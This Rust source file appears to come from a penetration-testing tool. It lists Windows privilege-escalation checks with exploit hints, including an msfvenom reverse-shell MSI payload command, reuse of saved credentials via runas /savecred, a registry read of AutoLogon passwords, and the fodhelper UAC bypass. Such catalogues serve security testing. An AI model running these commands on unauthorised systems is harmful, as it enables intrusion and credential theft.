//! Windows privilege escalation — token manipulation, service exploits, UAC bypass, Potato attacks.

use serde::{Deserialize, Serialize};

/// Windows priv esc vector.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct WindowsPrivEsc {
    /// Name.
    pub name: String,
    /// Category.
    pub category: WindowsEscCategory,
    /// Check command.
    pub check_command: String,
    /// Exploit details.
    pub exploit_hint: String,
    /// MITRE technique.
    pub mitre_technique: String,
}

/// Windows escalation categories.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub enum WindowsEscCategory {
    /// Token manipulation.
    TokenManipulation,
    /// Service misconfiguration.
    ServiceMisconfig,
    /// UAC bypass.
    UacBypass,
    /// Unquoted service path.
    UnquotedServicePath,
    /// DLL hijacking.
    DllHijack,
    /// AlwaysInstallElevated.
    AlwaysInstallElevated,
    /// Scheduled task abuse.
    ScheduledTask,
    /// Registry abuse.
    RegistryAbuse,
    /// Potato attack.
    PotatoAttack,
    /// Kernel exploit.
    KernelExploit,
}

/// Windows priv esc checks.
pub fn windows_checks() -> Vec<WindowsPrivEsc> {
    vec![
        WindowsPrivEsc { name: "Unquoted service paths".into(), category: WindowsEscCategory::UnquotedServicePath, check_command: "wmic service get name,displayname,pathname,startmode | findstr /i \"auto\" | findstr /i /v \"C:\\Windows\"".into(), exploit_hint: "Place malicious exe in unquoted path gap".into(), mitre_technique: "T1574.009".into() },
        WindowsPrivEsc { name: "AlwaysInstallElevated".into(), category: WindowsEscCategory::AlwaysInstallElevated, check_command: "reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated".into(), exploit_hint: "msfvenom -p windows/x64/shell_reverse_tcp -f msi".into(), mitre_technique: "T1548.002".into() },
        WindowsPrivEsc { name: "SeImpersonatePrivilege".into(), category: WindowsEscCategory::PotatoAttack, check_command: "whoami /priv | findstr SeImpersonate".into(), exploit_hint: "Use JuicyPotato/PrintSpoofer/GodPotato".into(), mitre_technique: "T1134.001".into() },
        WindowsPrivEsc { name: "Modifiable services".into(), category: WindowsEscCategory::ServiceMisconfig, check_command: "accesschk.exe /accepteula -uwcqv \"Everyone\" *".into(), exploit_hint: "Modify service binary path to payload".into(), mitre_technique: "T1574.010".into() },
        WindowsPrivEsc { name: "Saved credentials".into(), category: WindowsEscCategory::RegistryAbuse, check_command: "cmdkey /list".into(), exploit_hint: "runas /savecred /user:admin cmd.exe".into(), mitre_technique: "T1552.001".into() },
        WindowsPrivEsc { name: "AutoLogon credentials".into(), category: WindowsEscCategory::RegistryAbuse, check_command: "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\"".into(), exploit_hint: "Extract DefaultUserName and DefaultPassword".into(), mitre_technique: "T1552.001".into() },
        WindowsPrivEsc { name: "UAC bypass (fodhelper)".into(), category: WindowsEscCategory::UacBypass, check_command: "reg query HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command".into(), exploit_hint: "Set registry key then run fodhelper.exe".into(), mitre_technique: "T1548.002".into() },
    ]
}

/// Potato attack variants.
pub fn potato_attacks() -> Vec<(&'static str, &'static str)> {
    vec![
        ("JuicyPotato", "Requires SeImpersonate + CLSID for target Windows version"),
        ("PrintSpoofer", "SeImpersonate, works on Windows 10/Server 2019"),
        ("RoguePotato", "SeImpersonate, redirects OXID resolution"),
        ("GodPotato", "Works on all Windows versions with SeImpersonate"),
        ("SweetPotato", "Combined Potato attacks in one tool"),
        ("EfsPotato", "Leverages EFS service for token impersonation"),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_windows_checks() {
        let checks = windows_checks();
        assert!(checks.len() >= 6);
    }

    #[test]
    fn test_potato_attacks() {
        assert!(potato_attacks().len() >= 5);
    }
}
